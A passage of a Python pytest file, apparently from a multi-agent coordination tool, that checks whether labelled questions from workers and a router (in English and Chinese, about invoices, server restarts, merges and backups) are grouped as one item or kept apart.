    ("Invoices: never round totals?", "Invoices: round totals?"),
    ("Access: only admins see totals?", "Access: admins see totals?"),
    ("Toolbar: delete button red or grey?", "Toolbar: button red or grey?"),
    ("Site: store page live?", "Site: page live?"),
    ("账单：四舍五入总额到分还是到元？", "收据：总额到分还是到元？"),
    ("PR 12：现在合并吗？", "PR 13：现在合并吗？"),
    ("【预发】重启服务吗？", "【生产】重启服务吗？"),
    ("重启：计费服务器吗？", "重启：服务器吗？"),
    ("运维：重启计费服务器吗？", "运维：重启服务器吗？"),
    ("清理：客户备份保留一个月吗？", "清理：备份保留一个月吗？"),
    ("账单：月度总额到分还是到元？", "账单：总额到分还是到元？"),
    ("上传：重试次数 3 还是 5？", "上传：次数 3 还是 5？"),
    ("资料：显示名称必填吗？", "资料：名称必填吗？"),
]


@pytest.mark.parametrize(
    ("label", "pairs"),
    [(label, LABELLED) for label in LABELS] + [(label, HAN_LABELLED) for label in HAN_LABELS],
)
def test_a_label_before_two_questions_makes_them_no_two_choices(label, pairs):
    """0.1.83 RC1 (page QA, M2): the verb after a label was read as a closer name of the thing
    after it, as "billing" is in "the billing server"."""
    for one, other in pairs:
        for first, then in ((one, other), (other, one)):
            assert likeness(label + first, label + then)[0] == "same", (first, then)


@pytest.mark.parametrize(("one", "other"), LABELLED_APART)
def test_another_label_or_a_closer_name_after_one_is_another_choice(one, other):
    assert likeness(one, other)[0] != "same"
    assert likeness(other, one)[0] != "same"


@pytest.mark.parametrize(
    ("card", "report", "note", "options"),
    [
        (
            "Invoices: round totals to cents or to whole units?",
            "Invoices: totals in whole units or cents?",
            "Invoices: your call: totals in cents or whole units?",
            ["Cents", "Whole units"],
        ),
        (
            "账单：四舍五入总额到分还是到元？",
            "账单：总额到分还是到元？",
            "账单：请定一下，总额到分还是到元？",
            ["到分", "到元"],
        ),
    ],
)
async def test_a_labelled_choice_of_two_workers_and_the_router_is_one_item(
    harness, card, report, note, options
):
    runtime = await harness.connect()
    one = await spawn(runtime, harness.router_id, "Billing API")
    two = await spawn(runtime, harness.router_id, "Billing page", why_new="parallel")
    for worker in (one, two):
        harness.store.set(f"req:{worker['task_id']}", "9001")
    await ask(runtime, one["session_id"], card, options)
    await call_tool(runtime, "report", two["session_id"], status="question", summary=report,
                    options=options)  # fmt: skip
    await call_tool(runtime, "notify_owner", harness.router_id, needs_action=True, text=note)
    [subject] = runtime.snapshot()["subjects"]
    assert subject["asked_by"] == "asked by 2 workers + the Router"


def test_a_question_asked_in_slack_is_not_another_with_the_same_options():
    """A question a worker went on without, asked again, stays the one posted in its Slack
    thread; another command among the same options is posted as its own."""
    from chiefofstaff.conversations import Conversations

    def shown(question):
        return {"question": question, "options": ALLOW}

    assert Conversations.similar(shown(NPM), shown("OK to run npm test?"))
    assert not Conversations.similar(shown(NPM), shown(CURL))
    assert not Conversations.similar(shown("Run the next step?"), shown(CURL))
